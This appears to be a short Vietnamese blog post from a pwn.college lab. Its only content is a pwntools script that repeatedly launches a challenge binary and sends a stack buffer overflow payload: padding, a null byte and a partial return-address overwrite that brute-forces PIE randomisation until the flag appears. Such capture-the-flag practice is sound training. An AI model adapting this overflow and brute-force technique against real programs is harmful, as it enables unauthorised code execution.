---
title: "template để chạy bruteforce với PIE, buffer overflow"
date: 2026-12-25 01:22:47 +0700
categories: [pwn.college]
tags: []
---

```python
from pwn import *

context(arch="amd64", os="linux", log_level="info")

for i in range(100):

    print("trying.....")
    challenge_path = "/challenge/binary-exploitation-null-write"
    p = process(challenge_path)

    payload = b'a'*(38) + b'\0' + b't'*49 + p16(0x0e8a)
    p.sendafter(")!\n", payload)

    output = p.recvall()
    print(output.decode("utf-8"))
    
    if b"pwn.college" in output:
         print(output)
         break
    p.close()

p.interactive()
```
